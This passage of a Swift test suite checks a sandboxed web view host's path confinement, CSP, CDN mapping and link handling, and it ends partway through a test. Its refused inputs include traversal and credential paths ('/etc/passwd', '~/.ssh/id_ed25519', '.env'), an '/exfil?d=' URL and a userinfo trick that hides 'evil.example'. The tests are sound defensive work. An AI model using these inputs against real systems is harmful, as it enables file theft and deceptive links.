import CryptoKit
import Foundation
import Network
import Testing
import UIKit
import WebKit

@testable import Oppi

// MARK: - Unit tests (no WebView)

@Suite("Sandbox web host: path confinement, CSP, import map, MIME, navigation")
struct SandboxWebHostSchemeUnitTests {
    @Test("path confinement refuses traversal, encoded traversal, absolute, and /files/current paths", arguments: [
        "",
        "/",
        "/etc/passwd",
        "~/secret.txt",
        "../secret.txt",
        "a/../../secret.txt",
        "sub/..",
        "%2e%2e/secret.txt",
        "%2E%2e/secret.txt",
        "%252e%252e/secret.txt",
        "a/%2e%2e/b",
        "a%2fb",
        "a\\b.js",
        "a%5cb.js",
        "a\0b.js",
        "a%00b.js",
        "file:///etc/passwd",
        "https://example.com/a.js",
        "files/current",
        "files/current/sidecars",
        "files/current/media-info",
        "files/current/media-artwork",
        "a//b.js",
        "dir/",
    ])
    func pathConfinementRefusesUnsafePaths(path: String) {
        #expect(throws: PageSourceError.forbidden) {
            _ = try SandboxWebPathConfinement.normalizeRelativePath(path)
        }
    }

    @Test("path confinement accepts safe relative paths and normalizes dot segments")
    func pathConfinementAcceptsSafeRelativePaths() throws {
        #expect(try SandboxWebPathConfinement.normalizeRelativePath("index.html") == "index.html")
        #expect(try SandboxWebPathConfinement.normalizeRelativePath("./style.css") == "style.css")
        #expect(try SandboxWebPathConfinement.normalizeRelativePath("assets/img/hero.png") == "assets/img/hero.png")
        #expect(try SandboxWebPathConfinement.normalizeRelativePath("assets/./app.mjs") == "assets/app.mjs")
    }

    @Test("scheme route parser enforces host match, prefix, and raw percent-encoded traversal")
    func schemeRouteParserEnforcesHostAndEncoding() throws {
        let host = "view-1234"
        let pageURL = testUnwrap(URL(string: "oppi-view://view-1234/page/sub/app.js"))
        #expect(try SandboxWebPathConfinement.parseSchemeRoute(from: pageURL, expectedHost: host) == .page(relativePath: "sub/app.js"))

        let libURL = testUnwrap(URL(string: "oppi-view://view-1234/lib/three/0.187.0/addons/controls/OrbitControls.js"))
        #expect(
            try SandboxWebPathConfinement.parseSchemeRoute(from: libURL, expectedHost: host)
                == .lib(name: "three", version: "0.187.0", relativePath: "addons/controls/OrbitControls.js")
        )

        let forbiddenURLs = [
            "oppi-view://other-view/page/index.html",
            "https://view-1234/page/index.html",
            "oppi-view://view-1234/secret.txt",
            "oppi-view://view-1234/page/%2e%2e/secret.txt",
            "oppi-view://view-1234/page/%252e%252e/secret.txt",
            "oppi-view://view-1234/lib/three/0.187.0",
            "oppi-view://view-1234/files/current",
        ]
        for raw in forbiddenURLs {
            let url = testUnwrap(URL(string: raw))
            #expect(throws: PageSourceError.forbidden) {
                _ = try SandboxWebPathConfinement.parseSchemeRoute(from: url, expectedHost: host)
            }
        }
    }

    @Test("local folder page source refuses every symlink below its root, returns 404 for missing files")
    func localFolderPageSourceConfinement() async throws {
        let fm = FileManager.default
        let base = fm.temporaryDirectory.appendingPathComponent("oppi-page-source-\(UUID().uuidString)", isDirectory: true)
        let pageRoot = base.appendingPathComponent("page", isDirectory: true)
        let outsideDir = base.appendingPathComponent("outside", isDirectory: true)
        try fm.createDirectory(at: pageRoot, withIntermediateDirectories: true)
        try fm.createDirectory(at: outsideDir, withIntermediateDirectories: true)
        defer { try? fm.removeItem(at: base) }

        let styleFile = pageRoot.appendingPathComponent("style.css")
        try Data("body { color: red; }".utf8).write(to: styleFile)
        let outsideSecret = outsideDir.appendingPathComponent("secret.txt")
        try Data("top-secret".utf8).write(to: outsideSecret)

        // Symlink to outside file
        let escapingFileLink = pageRoot.appendingPathComponent("escape.txt")
        try fm.createSymbolicLink(at: escapingFileLink, withDestinationURL: outsideSecret)

        // Symlink to outside directory
        let escapingDirLink = pageRoot.appendingPathComponent("escape-dir")
        try fm.createSymbolicLink(at: escapingDirLink, withDestinationURL: outsideDir)

        // Dangling symlink
        let danglingLink = pageRoot.appendingPathComponent("dangling.txt")
        try fm.createSymbolicLink(atPath: danglingLink.path, withDestinationPath: "/nonexistent/outside/path")

        // Valid internal symlink pointing inside pageRoot
        let internalLink = pageRoot.appendingPathComponent("alias.css")
        try fm.createSymbolicLink(at: internalLink, withDestinationURL: styleFile)

        let source = LocalFolderPageSource(rootURL: pageRoot)

        let (cssData, cssMime) = try await source.read(relativePath: "style.css")
        #expect(String(decoding: cssData, as: UTF8.self) == "body { color: red; }")
        #expect(cssMime == "text/css")

        // Even a symlink that stays inside the root is refused: no link is followed below it.
        await #expect(throws: PageSourceError.forbidden) {
            _ = try await source.read(relativePath: "alias.css")
        }
        await #expect(throws: PageSourceError.forbidden) {
            _ = try await source.read(relativePath: "escape.txt")
        }
        await #expect(throws: PageSourceError.forbidden) {
            _ = try await source.read(relativePath: "escape-dir/secret.txt")
        }
        await #expect(throws: PageSourceError.forbidden) {
            _ = try await source.read(relativePath: "escape-dir/missing.txt")
        }
        await #expect(throws: PageSourceError.forbidden) {
            _ = try await source.read(relativePath: "dangling.txt")
        }
        await #expect(throws: PageSourceError.forbidden) {
            _ = try await source.read(relativePath: "../outside/secret.txt")
        }
        await #expect(throws: PageSourceError.forbidden) {
            _ = try await source.read(relativePath: "%2e%2e/outside/secret.txt")
        }
        await #expect(throws: PageSourceError.notFound) {
            _ = try await source.read(relativePath: "missing.css")
        }
        await #expect(throws: PageSourceError.notFound) {
            _ = try await source.read(relativePath: "style.css/inner.css")
        }

        // The root is pinned when the source is made: swapping its folder for a
        // symlink to elsewhere afterwards never serves the other folder.
        try Data("top-secret".utf8).write(to: outsideDir.appendingPathComponent("style.css"))
        try fm.moveItem(at: pageRoot, to: base.appendingPathComponent("page-moved", isDirectory: true))
        try fm.createSymbolicLink(at: pageRoot, withDestinationURL: outsideDir)
        await #expect(throws: PageSourceError.forbidden) {
            _ = try await source.read(relativePath: "style.css")
        }
    }

    @Test("local folder confined directory resolves a real subfolder and refuses a linked one")
    func localFolderConfinedDirectory() throws {
        let fm = FileManager.default
        let base = fm.temporaryDirectory.appendingPathComponent("oppi-confined-dir-\(UUID().uuidString)", isDirectory: true)
        let workspace = base.appendingPathComponent("workspace", isDirectory: true)
        let outside = base.appendingPathComponent("outside", isDirectory: true)
        try fm.createDirectory(at: workspace.appendingPathComponent("demo/sub"), withIntermediateDirectories: true)
        try fm.createDirectory(at: outside, withIntermediateDirectories: true)
        defer { try? fm.removeItem(at: base) }
        try fm.createSymbolicLink(at: workspace.appendingPathComponent("linked"), withDestinationURL: outside)

        let resolved = try LocalFolderPageSource.confinedDirectoryURL(relativeDirectory: "demo/sub", within: workspace)
        let expected = URL(fileURLWithPath: try #require(realpath(workspace.path, nil).map { pointer in
            defer { free(pointer) }
            return String(cString: pointer)
        })).appendingPathComponent("demo/sub")
        #expect(resolved.standardizedFileURL.path == expected.standardizedFileURL.path)
        #expect(throws: PageSourceError.forbidden) {
            _ = try LocalFolderPageSource.confinedDirectoryURL(relativeDirectory: "linked", within: workspace)
        }
        #expect(throws: PageSourceError.forbidden) {
            _ = try LocalFolderPageSource.confinedDirectoryURL(relativeDirectory: "../outside", within: workspace)
        }
    }

    @Test("server workspace page source scopes to base directory and propagates 403/404")
    func serverWorkspacePageSourceConfinementAndErrors() async throws {
        let recorded = LockedArray<String>()
        let source = try #require(ServerFolderPageSource(baseDirectory: "reports/q4") { path, pageRoot in
            recorded.append("\(pageRoot) \(path)")
            switch path {
            case "reports/q4/app.mjs":
                return Data("export const ok = 1;".utf8)
            case "reports/q4/deploy.pem":
                throw APIError.server(status: 403, message: "Credential file refused")
            default:
                throw APIError.server(status: 404, message: "Not found")
            }
        })

        let (jsData, jsMime) = try await source.read(relativePath: "app.mjs")
        #expect(String(decoding: jsData, as: UTF8.self) == "export const ok = 1;")
        #expect(jsMime == "text/javascript")
        #expect(recorded.snapshot == ["reports/q4 reports/q4/app.mjs"])

        await #expect(throws: PageSourceError.forbidden) {
            _ = try await source.read(relativePath: "deploy.pem")
        }
        await #expect(throws: PageSourceError.notFound) {
            _ = try await source.read(relativePath: "missing.json")
        }
        // Traversal, dot files and dot folders never reach the server closure.
        for refused in ["../secrets.txt", ".env", ".git/config", "assets/.hidden/x.js"] {
            await #expect(throws: PageSourceError.forbidden, "\(refused)") {
                _ = try await source.read(relativePath: refused)
            }
        }
        #expect(recorded.snapshot.count == 3)

        // A folder that is absolute or leaves its root is not a page folder.
        for base in ["/", "/Users/me/site", "~/site", "../site", "reports/../../etc"] {
            #expect(ServerFolderPageSource(baseDirectory: base) { _, _ in Data() } == nil, "\(base)")
        }
        let root = try #require(ServerFolderPageSource(baseDirectory: ".") { _, _ in Data() })
        #expect(try root.resolveServerPath(for: "index.css") == "index.css")
        #expect(root.pageRoot == ".")
    }

    @Test("a host page folder reads only below itself, with credential files left out")
    func hostFolderPageSourceConfinement() async throws {
        let recorded = LockedArray<String>()
        let excludedCredentials = LockedArray<Bool>()
        let source = try #require(ServerFolderPageSource(absoluteFolder: "/Users/me/fun/stage-demo", fetchBytes: FileViewerFileAccess.pageFolderRead(offered: { true }) { path, pageRoot in
            recorded.append(path)
            excludedCredentials.append(APIClient.excludesCredentialFiles)
            #expect(pageRoot == "/Users/me/fun/stage-demo")
            switch path {
            case "/Users/me/fun/stage-demo/app.js": return Data("export {};".utf8)
            case "/Users/me/fun/stage-demo/deploy.pem": throw APIError.codedServer(status: 403, message: "Credential file not included", code: "credential_file")
            default: throw APIError.server(status: 404, message: "Not found")
            }
        }))
        let (data, mime) = try await source.read(relativePath: "./app.js")
        #expect(String(decoding: data, as: UTF8.self) == "export {};")
        #expect(mime == "text/javascript")
        await #expect(throws: PageSourceError.forbidden) { _ = try await source.read(relativePath: "deploy.pem") }
        await #expect(throws: PageSourceError.notFound) { _ = try await source.read(relativePath: "assets/missing.png") }
        // Traversal, absolute and encoded escapes never reach the server.
        for escape in [
            "../secret.txt", "assets/../../secret.txt", "/etc/passwd", "~/.ssh/id_ed25519",
            "%2e%2e/secret.txt", "..%2fsecret.txt", "assets//x.js", "file:///etc/passwd", "a\\..\\b",
            ".env", ".git/config", "assets/.cache/x.js",
        ] {
            await #expect(throws: PageSourceError.forbidden, "\(escape)") { _ = try await source.read(relativePath: escape) }
        }
        #expect(recorded.snapshot == [
            "/Users/me/fun/stage-demo/app.js", "/Users/me/fun/stage-demo/deploy.pem", "/Users/me/fun/stage-demo/assets/missing.png",
        ])
        #expect(excludedCredentials.snapshot == [true, true, true])

        // The page's folder may itself sit in a dot folder; only what it reads may not.
        let home = try #require(ServerFolderPageSource(absoluteFolder: "~/.config/fun/stage-demo") { _, _ in Data() })
        #expect(try home.resolveServerPath(for: "index.js") == "~/.config/fun/stage-demo/index.js")
        #expect(home.pageRoot == "~/.config/fun/stage-demo")
        let project = try #require(ServerFolderPageSource(absoluteFolder: "~/Desktop/proj") { _, _ in Data() })
        #expect(try project.resolveServerPath(for: "a.js") == "~/Desktop/proj/a.js")
        // Only a plain absolute or home folder names one folder, and the whole disk,
        // the whole home and its broad user folders name none: those pages load alone.
        for folder in [
            "", ".", "site", "~user/site", "/Users/me/../other", "/Users/./me", "/Users//me", "/Users/me/",
            "~/a/../../etc", "/Users/me\\x", "/Users/me\0/x",
            "/", "~", "~/Desktop", "~/documents", "~/Downloads", "~/Library",
        ] {
            #expect(ServerFolderPageSource(absoluteFolder: folder) { _, _ in Data() } == nil, "\(folder)")
        }
    }

    @Test("a server that does not hold page reads to the folder gets none, so the page loads alone")
    func pageFolderReadWithoutServerConfinement() async throws {
        let recorded = LockedArray<String>()
        let source = try #require(ServerFolderPageSource(absoluteFolder: "/Users/me/site", fetchBytes: FileViewerFileAccess.pageFolderRead(offered: { false }) { path, _ in
            recorded.append(path)
            return Data()
        }))
        await #expect(throws: PageSourceError.notFound) { _ = try await source.read(relativePath: "app.js") }
        #expect(recorded.snapshot.isEmpty)
    }

    @Test("a library file is read only at its manifest path, never a same-named bundle file")
    func libraryFileReadsExactManifestPathOnly() throws {
        let fm = FileManager.default
        let root = fm.temporaryDirectory.appendingPathComponent("oppi-lib-exact-\(UUID().uuidString)", isDirectory: true)
        try fm.createDirectory(at: root, withIntermediateDirectories: true)
        defer { try? fm.removeItem(at: root) }
        // Only a top-level file of the same name exists, not the manifest's path.
        try Data("export const wrong = 1;".utf8).write(to: root.appendingPathComponent("demo.mjs"))
        let manifest = try SandboxWebLibraryManifest.decode(from: Data("""
        {"resources": "r", "libraries": [{"name": "demo", "version": "1.0.0", "runtime": "web",
          "files": [{"path": "Libraries/demo/1.0.0/demo.mjs"}], "importMap": {"demo": "demo.mjs"}}]}
        """.utf8))
        #expect(throws: PageSourceError.notFound) {
            _ = try manifest.readLibraryFile(name: "demo", version: "1.0.0", relativePath: "demo.mjs", resourceRootURL: root)
        }

        let libDir = root.appendingPathComponent("Libraries/demo/1.0.0", isDirectory: true)
        try fm.createDirectory(at: libDir, withIntermediateDirectories: true)
        try Data("export const right = 1;".utf8).write(to: libDir.appendingPathComponent("demo.mjs"))
        let file = try manifest.readLibraryFile(name: "demo", version: "1.0.0", relativePath: "demo.mjs", resourceRootURL: root)
        #expect(String(decoding: file.data, as: UTF8.self) == "export const right = 1;")
        #expect(file.mimeType == "text/javascript")
    }

    @Test("hosted document CSP enforces RD4 unsafe-inline, connect-src self/oppi-cdn/blob/data, and zero remote network")
    func hostedDocumentCSPMatchesSpecAndPhase0() {
        let policy = SandboxWebHost.hostedDocumentContentSecurityPolicy
        #expect(policy.contains("default-src 'none'"))
        #expect(policy.contains("script-src oppi-view: oppi-cdn: 'unsafe-inline'"))
        #expect(!policy.contains("nonce-"))
        #expect(policy.contains("style-src oppi-view: oppi-cdn: 'unsafe-inline'"))
        #expect(policy.contains("img-src oppi-view: oppi-cdn: data: blob:"))
        // Inline data: fonts (lil-gui's @font-face) load; fonts still reach no http(s) origin.
        #expect(policy.contains("font-src oppi-view: oppi-cdn: data:;"))
        #expect(policy.contains("media-src oppi-view: oppi-cdn: blob:"))
        #expect(policy.contains("connect-src 'self' oppi-cdn: blob: data:;"))
        #expect(policy.contains("worker-src 'none'"))
        #expect(policy.contains("frame-src 'none'"))
        #expect(policy.contains("object-src 'none'"))
        #expect(policy.contains("frame-ancestors 'none'"))
        #expect(policy.contains("base-uri 'none'"))
        #expect(policy.contains("form-action 'none'"))
        #expect(!policy.contains("http:"))
        #expect(!policy.contains("https:"))

        let internetPolicy = SandboxWebHost.hostedDocumentInternetAllowedContentSecurityPolicy
        #expect(internetPolicy.contains("script-src oppi-view: oppi-cdn: http: https: 'unsafe-inline'"))
        #expect(internetPolicy.contains("connect-src 'self' oppi-cdn: http: https: blob: data:"))
        #expect(internetPolicy.contains("frame-ancestors 'none'"))
    }

    @Test("import map builder reads manifest web libraries only")
    func importMapBuilderReadsWebLibraries() throws {
        let json = """
        {
          "resources": "clients/apple/Oppi/Resources",
          "libraries": [
            {
              "name": "vega",
              "version": "6.4.0",
              "runtime": "jsc",
              "files": [{"path": "VegaEngine/vega.min.js"}],
              "importMap": {"vega": "vega.min.js"}
            },
            {
              "name": "three",
              "version": "0.187.0",
              "runtime": "web",
              "files": [
                {"path": "Libraries/three/0.187.0/three.module.js"},
                {"path": "Libraries/three/0.187.0/addons/controls/OrbitControls.js"}
              ],
              "importMap": {
                "three": "three.module.js",
                "three/addons/": "addons/"
              }
            }
          ]
        }
        """
        let manifest = try SandboxWebLibraryManifest.decode(from: Data(json.utf8))
        #expect(manifest.imports(forViewHost: "abc-123") == [
            "three": "oppi-view://abc-123/lib/three/0.187.0/three.module.js",
            "three/addons/": "oppi-view://abc-123/lib/three/0.187.0/addons/",
        ])
        // The bundled protocol/libraries.json exposes three and its addons, nothing else.
        let bundled = SandboxWebLibraryManifest.loadBundled(bundle: Bundle(for: HTMLRenderView.self))
        #expect(bundled.imports(forViewHost: "abc-123") == [
            "three": "oppi-view://abc-123/lib/three/0.187.0/three.module.js",
            "three/addons/": "oppi-view://abc-123/lib/three/0.187.0/addons/",
        ])
    }

    @Test("CDN addresses agents write map to the one bundled three.js, whatever version they name", arguments: [
        ("unpkg.com", "three@0.160.0/build/three.module.js", "three.module.js"),
        ("unpkg.com", "three@0.160.0/build/three.module.min.js", "three.module.js"),
        ("unpkg.com", "three", "three.module.js"),
        ("unpkg.com", "three@0.150.1/build/three.core.js", "three.core.js"),
        ("unpkg.com", "three@0.183.0/examples/jsm/controls/OrbitControls.js", "addons/controls/OrbitControls.js"),
        ("cdn.jsdelivr.net", "npm/three@0.170.0/build/three.module.js", "three.module.js"),
        ("cdn.jsdelivr.net", "npm/three@0.160/+esm", "three.module.js"),
        ("cdn.jsdelivr.net", "npm/three@0.170.0/examples/jsm/loaders/GLTFLoader.js", "addons/loaders/GLTFLoader.js"),
        ("cdn.jsdelivr.net", "npm/three@0.170.0/examples/jsm/controls/OrbitControls.js/+esm", "addons/controls/OrbitControls.js"),
        ("cdn.jsdelivr.net", "npm/three@0.170.0/addons/utils/BufferGeometryUtils.js", "addons/utils/BufferGeometryUtils.js"),
        ("esm.sh", "three@0.160.0", "three.module.js"),
        ("esm.sh", "v135/three@0.150.0", "three.module.js"),
        ("esm.sh", "three@0.160.0/examples/jsm/controls/OrbitControls.js", "addons/controls/OrbitControls.js"),
        ("esm.sh", "three@0.160/addons/controls/OrbitControls", "addons/controls/OrbitControls.js"),
        ("cdnjs.cloudflare.com", "ajax/libs/three.js/0.160.0/three.module.min.js", "three.module.js"),
    ])
    func cdnAddressesMapToBundledFiles(host: String, path: String, expected: String) throws {
        let bundled = SandboxWebLibraryManifest.loadBundled(bundle: Bundle(for: HTMLRenderView.self))
        let file = try #require(SandboxWebCDN.libraryFile(host: host, path: path, manifest: bundled), "\(host)/\(path)")
        #expect(file.name == "three")
        #expect(file.bundledVersion == "0.187.0")
        #expect(file.relativePath == expected)
    }

    @Test("a CDN address Oppi does not bundle maps to nothing", arguments: [
        ("unpkg.com", "lil-gui@0.19.2/dist/lil-gui.esm.js"),
        ("unpkg.com", "three@0.160.0/examples/jsm/controls/TrackballControls.js"),
        ("unpkg.com", "@scope/three@1.0.0/index.js"),
        ("cdnjs.cloudflare.com", "ajax/libs/three.js/r128/three.min.js"),
        ("cdn.jsdelivr.net", "gh/mrdoob/three.js@r160/build/three.module.js"),
        ("cdn.jsdelivr.net", "npm/three-stdlib@2.29.0/index.js"),
        ("example.com", "three@0.160.0/build/three.module.js"),
    ])
    func unbundledCDNAddressesMapToNothing(host: String, path: String) {
        let bundled = SandboxWebLibraryManifest.loadBundled(bundle: Bundle(for: HTMLRenderView.self))
        #expect(SandboxWebCDN.libraryFile(host: host, path: path, manifest: bundled) == nil, "\(host)/\(path)")
    }

    @Test("CDN routes parse only for known CDN hosts on oppi-cdn:// and confined oppi-view:// paths")
    func cdnRouteParsing() throws {
        let host = "view-1"
        func viewRoute(_ path: String) throws -> SandboxWebRoute {
            try SandboxWebPathConfinement.parseSchemeRoute(from: testUnwrap(URL(string: "oppi-view://\(host)/\(path)")), expectedHost: host)
        }
        let cdnURL = testUnwrap(URL(string: "oppi-cdn://unpkg.com/three@0.160.0/build/three.module.js"))
        #expect(try SandboxWebPathConfinement.parseSchemeRoute(from: cdnURL, expectedHost: host) == .cdn(url: cdnURL))
        #expect(try viewRoute("oppi/notices") == .notices)
        for refused in [
            "oppi-cdn://example.com/three.js",
            "oppi-view://\(host)/cdn/unpkg.com/three.js",
            "oppi-view://\(host)/oppi/other",
            "oppi-view://\(host)/oppi/missing",
        ] {
            #expect(throws: PageSourceError.forbidden, "\(refused)") {
                _ = try SandboxWebPathConfinement.parseSchemeRoute(from: testUnwrap(URL(string: refused)), expectedHost: host)
            }
        }
    }

    @Test("a hosted page rewrites only CDN script/link attributes and import-map targets, merges maps, and adds the host's head")
    func hostedPagePreparation() throws {
        let page = """
        <!doctype html><html><head><title>T</title>
        <script type="importmap">{"imports": {"three": "https://cdn.jsdelivr.net/npm/three@0.160.0/build/three.module.js", "lil-gui": "https://unpkg.com/lil-gui@0.19.0/x.js"}}</script>
        </head><body>
        <script type="module" src="https://unpkg.com/three@0.160.0/examples/jsm/controls/OrbitControls.js"></script>
        <script type="module">import x from "https://example.com/x.js";</script>
        </body></html>
        """
        let hosted = SandboxWebHost.hostedPage(page, viewHost: "v1", hostImports: ["three/addons/": "oppi-view://v1/lib/three/0.187.0/addons/"])
        // CDN script src and import-map targets route to oppi-cdn://; any other host stays for CSP and the blocker.
        #expect(hosted.contains(#"src="oppi-cdn://unpkg.com/three@0.160.0/examples/jsm/controls/OrbitControls.js""#))
        #expect(hosted.contains("https://example.com/x.js"))
        #expect(!hosted.contains("https://unpkg.com") && !hosted.contains("https://cdn.jsdelivr.net"))
        // One import map: the page's entries over the host's, first in <head>, with the defaults and the notice.
        #expect(hosted.components(separatedBy: #"type="importmap""#).count == 2)
        let headStart = try #require(hosted.range(of: "<head>"))
        let rest = hosted[headStart.upperBound...]
        #expect(rest.hasPrefix(#"<meta name="viewport" content="width=device-width, initial-scale=1"><style>"#))
        #expect(hosted.contains(#"<script type="importmap">{"imports":{"lil-gui":"oppi-cdn://unpkg.com/lil-gui@0.19.0/x.js","three":"oppi-cdn://cdn.jsdelivr.net/npm/three@0.160.0/build/three.module.js","three/addons/":"oppi-view://v1/lib/three/0.187.0/addons/"}}</script>"#))
        #expect(hosted.contains(SandboxWebHost.loadErrorNoticeScript))
        #expect(hosted.contains(SandboxWebHost.hostedPageDefaults))

        // A page with its own viewport keeps it alone; one with no head gets one after its doctype.
        let own = SandboxWebHost.hostedPage(
            #"<html><head><meta name="viewport" content="width=500"></head></html>"#, viewHost: "v1", hostImports: [:]
        )
        #expect(own.components(separatedBy: "name=\"viewport\"").count == 2)
        let bare = SandboxWebHost.hostedPage("<!DOCTYPE html><body><canvas></canvas></body>", viewHost: "v1", hostImports: [:])
        #expect(bare.hasPrefix("<!DOCTYPE html><meta name="))
        // A map that is not JSON stays for WebKit to report.
        let broken = SandboxWebHost.hostedPage(#"<head><script type="importmap">{nope</script></head>"#, viewHost: "v1", hostImports: [:])
        #expect(broken.contains("{nope"))
    }

    @Test("bundled web libraries match manifest SHA-256 hashes, stay under 3 MB budget, and resolve every importMap entry")
    func bundledWebLibrariesMatchManifestHashesBudgetAndImportMap() throws {
        let appBundle = Bundle(for: HTMLRenderView.self)
        let manifest = SandboxWebLibraryManifest.loadBundled(bundle: appBundle)
        let webLibraries = manifest.libraries.filter(\.isWebRuntime)
        #expect(!webLibraries.isEmpty)

        var totalWebBytes = 0
        for library in webLibraries {
            let prefix = "Libraries/\(library.name)/\(library.version)/"
            for file in library.files {
                #expect(file.path.hasPrefix(prefix), "Expected \(file.path) to start with \(prefix)")
                let relativePath = String(file.path.dropFirst(prefix.count))
                let loaded = try manifest.readLibraryFile(
                    name: library.name,
                    version: library.version,
                    relativePath: relativePath,
                    resourceRootURL: appBundle.resourceURL
                )
                let expectedBytes = try #require(file.bytes)
                let expectedSHA256 = try #require(file.sha256)
                #expect(loaded.data.count == expectedBytes, "Size mismatch for \(file.path)")
                let actualSHA256 = SHA256.hash(data: loaded.data)
                    .map { String(format: "%02x", $0) }
                    .joined()
                #expect(actualSHA256 == expectedSHA256, "SHA-256 mismatch for \(file.path)")
                if relativePath.hasSuffix(".js") || relativePath.hasSuffix(".mjs") {
                    #expect(loaded.mimeType == "text/javascript")
                }
                totalWebBytes += loaded.data.count
            }

            for (specifier, rawTarget) in library.importMap {
                let target = rawTarget.hasPrefix("/") ? String(rawTarget.dropFirst()) : rawTarget
                if target.hasSuffix("/") {
                    let matching = library.files.filter { $0.path.hasPrefix(prefix + target) }
                    #expect(!matching.isEmpty, "Import map prefix \(specifier) has no bundled files")
                    for file in matching {
                        let rel = String(file.path.dropFirst(prefix.count))
                        let url = try #require(URL(string: "oppi-view://view-test/lib/\(library.name)/\(library.version)/\(rel)"))
                        #expect(
                            try SandboxWebPathConfinement.parseSchemeRoute(from: url, expectedHost: "view-test")
                                == .lib(name: library.name, version: library.version, relativePath: rel)
                        )
                    }
                } else {
                    let url = try #require(URL(string: "oppi-view://view-test/lib/\(library.name)/\(library.version)/\(target)"))
                    #expect(
                        try SandboxWebPathConfinement.parseSchemeRoute(from: url, expectedHost: "view-test")
                            == .lib(name: library.name, version: library.version, relativePath: target)
                    )
                    _ = try manifest.readLibraryFile(
                        name: library.name,
                        version: library.version,
                        relativePath: target,
                        resourceRootURL: appBundle.resourceURL
                    )
                }
            }
        }

        let budgetBytes = 3 * 1024 * 1024
        #expect(totalWebBytes > 0)
        #expect(totalWebBytes <= budgetBytes)
    }

    @Test("MIME mapping covers JS modules, CSS, images, fonts, JSON, CSV, and glTF/GLB", arguments: [
        ("app.js", "text/javascript", "text/javascript; charset=utf-8"),
        ("mod.mjs", "text/javascript", "text/javascript; charset=utf-8"),
        ("style.css", "text/css", "text/css; charset=utf-8"),
        ("index.html", "text/html", "text/html; charset=utf-8"),
        ("data.json", "application/json", "application/json; charset=utf-8"),
        ("rows.csv", "text/csv", "text/csv; charset=utf-8"),
        ("hero.png", "image/png", "image/png"),
        ("photo.jpg", "image/jpeg", "image/jpeg"),
        ("icon.svg", "image/svg+xml", "image/svg+xml; charset=utf-8"),
        ("font.woff2", "font/woff2", "font/woff2"),
        ("font.ttf", "font/ttf", "font/ttf"),
        ("scene.gltf", "model/gltf+json", "model/gltf+json"),
        ("scene.glb", "model/gltf-binary", "model/gltf-binary"),
        ("unknown.bin", "application/octet-stream", "application/octet-stream"),
    ])
    func mimeMapping(path: String, expectedMime: String, expectedHeader: String) {
        let mime = SandboxWebMIME.mimeType(forPath: path)
        #expect(mime == expectedMime)
        #expect(SandboxWebMIME.contentTypeHeader(for: mime) == expectedHeader)
    }

    @Test("hosted document navigation allows only its own view host and tapped http(s) links", arguments: [
        ("oppi-view://view-a/page/index.html", WKNavigationType.other, SandboxWebHost.NavigationDecision.allow),
        ("oppi-view://view-a/page/sub.html", .linkActivated, .allow),
        ("oppi-view://view-a/page/submit", .formSubmitted, .cancel),
        ("oppi-view://view-b/page/index.html", .other, .cancel),
        ("oppi-view://view-b/page/index.html", .linkActivated, .cancel),
        ("https://example.com/docs", .linkActivated, .openExternally(URL(string: "https://example.com/docs")!)),
        ("http://example.com/docs", .linkActivated, .openExternally(URL(string: "http://example.com/docs")!)),
        ("https://example.com/auto", .other, .cancel),
        ("https://example.com/post", .formSubmitted, .cancel),
        ("https://example.com/files/current?path=/etc/passwd", .linkActivated, .cancel),
        ("about:blank", .other, .cancel),
        ("file:///etc/passwd", .linkActivated, .cancel),
        ("mailto:test@example.com", .linkActivated, .cancel),
    ])
    func hostedDocumentNavigationDecisions(
        urlString: String,
        type: WKNavigationType,
        expected: SandboxWebHost.NavigationDecision
    ) {
        let url = testUnwrap(URL(string: urlString))
        #expect(
            SandboxWebHost.hostedDocumentNavigationDecision(
                url: url,
                navigationType: type,
                allowedViewHost: "view-a"
            ) == expected
        )
    }

    @Test("hosted newWindowLink blocks programmatic window.open and allows only tapped http(s)")
    func hostedNewWindowLink() {
        let link = testUnwrap(URL(string: "https://example.com/docs"))
        #expect(SandboxWebHost.newWindowLink(for: link, navigationType: .linkActivated) == link)
        #expect(SandboxWebHost.newWindowLink(for: link, navigationType: .other) == nil)
        #expect(SandboxWebHost.newWindowLink(for: URL(string: "oppi-view://view-b/page/a.html"), navigationType: .linkActivated) == nil)
        #expect(SandboxWebHost.newWindowLink(for: URL(string: "https://example.com/files/current"), navigationType: .linkActivated) == nil)
        #expect(SandboxWebHost.isCurrentFileReadURL(testUnwrap(URL(string: "https://example.com/files/current?origin=host&path=/tmp/report.html"))))
        #expect(!SandboxWebHost.isCurrentFileReadURL(testUnwrap(URL(string: "https://example.com/files/currently"))))
    }

    @Test("the open-link confirm shortens a long address in the middle and keeps scheme and host whole")
    func linkAddressForDisplay() throws {
        let short = try #require(URL(string: "https://example.com/exfil?d=secret-row"))
        #expect(SandboxWebHost.linkAddressForDisplay(short) == short.absoluteString)

        let long = try #require(URL(string: "https://example.com:8443/exfil?d=" + String(repeating: "x", count: 5000) + "END"))
        let shown = SandboxWebHost.linkAddressForDisplay(long)
        #expect(shown.count <= SandboxWebHost.linkAddressLimit)
        #expect(shown.hasPrefix("https://example.com:8443/exfil?d=xxx"))
        #expect(shown.hasSuffix("xxxEND"))
        #expect(shown.contains("…"))

        // A long user info cannot hide the real host.
        let disguised = try #require(URL(string: "https://trusted.example" + String(repeating: "a", count: 2000)
            + "@evil.example/" + String(repeating: "p", count: 2000)))
        let disguisedShown = SandboxWebHost.linkAddressForDisplay(disguised)
        #expect(disguisedShown.count <= SandboxWebHost.linkAddressLimit)
        #expect(disguisedShown.hasPrefix("https://trusted.example"))
        #expect(disguisedShown.contains("@evil.example/"))

        // A host longer than a DNS name is shortened too, keeping its ends.
        let longHost = try #require(URL(string: "https://" + String(repeating: "h", count: 600) + ".evil.example:8443/"
            + String(repeating: "p", count: 600) + "END"))
        let longHostShown = SandboxWebHost.linkAddressForDisplay(longHost)
        #expect(longHostShown.count <= SandboxWebHost.linkAddressLimit)
        #expect(longHostShown.hasPrefix("https://hhh"))
        #expect(longHostShown.contains(".evil.example:8443/ppp"))
        #expect(longHostShown.hasSuffix("pppEND"))
    }

    @MainActor
    @Test("FileViewerFileAccess hosts every page with a source scoped to its own folder")
    func fileViewerFileAccessWiresPageSources() async throws {
        let fm = FileManager.default
        let root = fm.temporaryDirectory.appendingPathComponent("oppi-fva-\(UUID().uuidString)", isDirectory: true)
        let sub = root.appendingPathComponent("demo", isDirectory: true)
        try fm.createDirectory(at: sub, withIntermediateDirectories: true)
        defer { try? fm.removeItem(at: root) }
        try Data("/* ok */".utf8).write(to: sub.appendingPathComponent("style.css"))

        let localAccess = FileViewerFileAccess(
            source: .workspaceFile,
            serverId: DeviceHostIdentity.serverId,
            workspaceId: DeviceHostIdentity.defaultWorkspaceId,
